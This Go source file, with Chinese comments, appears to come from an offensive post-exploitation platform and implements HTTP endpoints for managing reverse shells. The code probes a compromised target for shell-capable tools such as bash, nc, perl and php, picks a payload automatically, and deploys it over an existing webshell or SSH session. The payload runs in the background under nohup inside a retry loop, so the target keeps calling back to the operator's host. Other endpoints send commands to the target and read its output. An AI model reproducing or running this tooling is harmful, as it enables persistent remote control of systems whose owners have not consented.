package server

import (
	"context"
	"errors"
	"log"
	"net/http"
	"strings"
	"time"

	"github.com/Domren/jingwei/db"
)

// 反弹 shell 的 HTTP 层。
//
// 路由挂在 /api/reverse-shells 下，与 /api/intranet/* 分开：内网会话要求目标上
// 已有落脚点（webshell 或 SSH），而反弹 shell 是「让目标主动连回来」，两者的
// 生命周期和撤离方式都不同，混在一个前缀下会让台账对不上。

// reverseShellProbeScript 只探测反弹 shell 用得上的工具。
// 不能复用 intranetProbeScript：那条脚本只查 socat/nc/ncat/ssh/chisel/python/
// busybox，不查 bash/perl/php，而这三者恰好是最隐蔽和最通用的载荷载体。
const reverseShellProbeScript = `for b in bash socat python3 perl nc ncat busybox php; do command -v "$b" >/dev/null 2>&1 && printf '__JW_BIN__%s\n' "$b"; done; echo __JW_DONE__`

type reverseShellCreateReq struct {
	// SessionID 用于探测目标有哪些工具，从而自动选载荷类型。
	SessionID int64 `json:"session_id"`
	// Kind 留空则按探测结果自动选型；显式指定则用指定类型。
	Kind string `json:"kind"`
	// CallbackHost 是告诉目标回连的地址（平台对外可达的 IP/域名）。
	CallbackHost string `json:"callback_host"`
	// CallbackPort 是回连端口，也是平台侧监听端口。
	CallbackPort int `json:"callback_port"`
	// BindHost 是平台侧监听地址，默认 0.0.0.0。
	BindHost string `json:"bind_host"`
	// Deploy 为真时，生成载荷后立即通过会话投递到目标。
	Deploy bool `json:"deploy"`
}

type reverseShellSendReq struct {
	Command string `json:"command"`
}

// createReverseShell 起一个监听器并返回载荷；可选地立即投递到目标。
func (s *Server) createReverseShell(w http.ResponseWriter, r *http.Request) {
	r.Body = http.MaxBytesReader(w, r.Body, 1<<20)
	var req reverseShellCreateReq
	if err := decode(r, &req); err != nil {
		writeErr(w, 400, "请求格式错误")
		return
	}
	if req.CallbackPort <= 0 || req.CallbackPort > 65535 {
		writeErr(w, 400, "callback_port 必须在 1-65535 之间")
		return
	}
	callbackHost := strings.TrimSpace(req.CallbackHost)
	if callbackHost == "" {
		writeErr(w, 400, "callback_host 不能为空（目标要回连的地址）")
		return
	}
	bindHost := strings.TrimSpace(req.BindHost)
	if bindHost == "" {
		bindHost = "0.0.0.0"
	}

	pg := s.pg(w)
	if pg == nil {
		return
	}

	// 选型：显式指定优先，否则按会话探测到的工具自动选。
	kind := ReverseShellKind(strings.TrimSpace(req.Kind))
	why := "按请求指定的类型生成"
	if kind == "" {
		bins, probeErr := s.reverseShellProbeBins(r.Context(), pg, req.SessionID)
		if probeErr != nil {
			writeErr(w, 400, probeErr.Error())
			return
		}
		var ok bool
		kind, why, ok = selectReverseShellKind(bins)
		if !ok {
			writeErr(w, 400, why)
			return
		}
	}

	cmd, err := buildReverseShellCommand(kind, callbackHost, req.CallbackPort)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}

	// 先落配置拿 ID，再 bind：ID 必须在 bind 之前确定，因为内存监听器要用 DB 的
	// ID（启动恢复时两边要对得上）。bind 失败就把刚写的行删掉，不留「配置在、
	// 实际没监听」的假状态。
	var sessionRef *int64
	if req.SessionID > 0 {
		v := req.SessionID
		sessionRef = &v
	}
	row, err := pg.CreateReverseShellListener(sessionRef, bindHost, req.CallbackPort, callbackHost, string(kind))
	if err != nil {
		writeErr(w, 400, "保存监听器配置失败："+err.Error())
		return
	}
	l, err := reverseShells.startWithID(row.ID, bindHost, req.CallbackPort, string(kind))
	if err != nil {
		if _, derr := pg.DeleteReverseShellListener(row.ID); derr != nil {
			log.Printf("[reverse-shell] 回滚监听器配置 #%d 失败: %v", row.ID, derr)
		}
		writeErr(w, 400, err.Error())
		return
	}

	body := map[string]any{
		"listener": l.snapshot(),
		"payload": ReverseShellPayload{
			Kind:    kind,
			Command: cmd,
			Why:     why,
		},
		"note": "监听器配置已持久化：平台重启后会重新监听该端口，目标端载荷带重试循环会自动回连",
	}

	if req.Deploy && req.SessionID > 0 {
		out, derr := s.reverseShellDeploy(r.Context(), pg, req.SessionID, cmd)
		if derr != nil {
			body["deploy_error"] = derr.Error()
			body["deployed"] = false
		} else {
			body["deployed"] = true
			body["deploy_output"] = out
		}
	}
	writeJSON(w, 200, body)
}

// reverseShellProbeBins 通过内网会话探测目标上有哪些工具。
// 复用 intranetExec，不另起一条执行链路——探测命令和后续投递走同一个会话，
// 目标侧的审计日志里是连续的。
func (s *Server) reverseShellProbeBins(ctx context.Context, pg *db.DB, sessionID int64) ([]string, error) {
	if sessionID <= 0 {
		return nil, errors.New("自动选型需要 session_id（用它探测目标有哪些工具）；或显式指定 kind")
	}
	sess, err := s.intranetSession(pg, sessionID)
	if err != nil {
		return nil, err
	}
	out := s.intranetExec(ctx, pg, sess, reverseShellProbeScript, 30*time.Second)
	if out.IsError {
		return nil, errors.New("探测目标环境失败：" + strings.TrimSpace(out.Output))
	}
	var bins []string
	for _, line := range strings.Split(out.Output, "\n") {
		line = strings.TrimSpace(line)
		if strings.HasPrefix(line, "__JW_BIN__") {
			bins = append(bins, strings.TrimPrefix(line, "__JW_BIN__"))
		}
	}
	if len(bins) == 0 {
		return nil, errors.New("目标上没有探测到任何可用于反弹 shell 的工具（bash/socat/python3/perl/nc/busybox/php）")
	}
	return bins, nil
}

// reverseShellDeploy 通过内网会话把载荷投到目标上执行。
// 载荷是长驻进程，所以必须后台化：直接 exec 会让会话卡到超时。
func (s *Server) reverseShellDeploy(ctx context.Context, pg *db.DB, sessionID int64, payload string) (string, error) {
	sess, err := s.intranetSession(pg, sessionID)
	if err != nil {
		return "", err
	}
	// nohup + 后台 + 立刻返回：反弹 shell 连上后由监听器接管，这条命令本身
	// 不应该阻塞会话。
	//
	// payload 外面包一层重试循环（wrapReverseShellRetry）：一次性回连命令连不上
	// 就退出，平台重启时监听器消失、目标上的载荷早就没了。包成循环后，平台恢复
	// 监听后目标会自己连回来，不需要重新投递。
	loop := wrapReverseShellRetry(payload)
	cmd := "nohup sh -c " + shQuote(loop) + " </dev/null >/dev/null 2>&1 & echo JW_RS_PID:$!"
	out := s.intranetExec(ctx, pg, sess, cmd, 30*time.Second)
	if out.IsError {
		return out.Output, errors.New("投递失败：" + strings.TrimSpace(out.Output))
	}
	return out.Output, nil
}

func (s *Server) listReverseShells(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]any{"listeners": reverseShells.list()})
}

func (s *Server) getReverseShell(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的监听器 ID")
		return
	}
	l, ok := reverseShells.get(id)
	if !ok {
		writeErr(w, 404, "监听器不存在或已关闭")
		return
	}
	writeJSON(w, 200, map[string]any{"listener": l.snapshot()})
}

func (s *Server) sendReverseShell(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的监听器 ID")
		return
	}
	l, ok := reverseShells.get(id)
	if !ok {
		writeErr(w, 404, "监听器不存在或已关闭")
		return
	}
	var req reverseShellSendReq
	if err := decode(r, &req); err != nil {
		writeErr(w, 400, "请求格式错误")
		return
	}
	if strings.TrimSpace(req.Command) == "" {
		writeErr(w, 400, "command 不能为空")
		return
	}
	if err := l.Write(req.Command); err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"sent": true})
}

func (s *Server) readReverseShell(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的监听器 ID")
		return
	}
	l, ok := reverseShells.get(id)
	if !ok {
		writeErr(w, 404, "监听器不存在或已关闭")
		return
	}
	out, err := l.ReadNonBlocking(65536)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{
		"output":   string(out),
		"listener": l.snapshot(),
	})
}

func (s *Server) deleteReverseShell(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的监听器 ID")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	if !reverseShells.remove(id) {
		writeErr(w, 404, "监听器不存在或已关闭")
		return
	}
	// 内存监听器关掉后同步删配置行，否则下次重启它会「复活」，
	// 重新占住端口等待一个早就不存在的载荷。
	if _, err := pg.DeleteReverseShellListener(id); err != nil {
		log.Printf("[reverse-shell] 删除监听器配置 #%d 失败（内存监听器已关闭）: %v", id, err)
	}
	writeJSON(w, 200, map[string]any{"closed": true})
}

func (s *Server) registerReverseShell(mux *http.ServeMux) {
	mux.HandleFunc("POST /api/reverse-shells", s.createReverseShell)
	mux.HandleFunc("GET /api/reverse-shells", s.listReverseShells)
	mux.HandleFunc("GET /api/reverse-shells/{id}", s.getReverseShell)
	mux.HandleFunc("POST /api/reverse-shells/{id}/send", s.sendReverseShell)
	mux.HandleFunc("GET /api/reverse-shells/{id}/output", s.readReverseShell)
	mux.HandleFunc("DELETE /api/reverse-shells/{id}", s.deleteReverseShell)
}
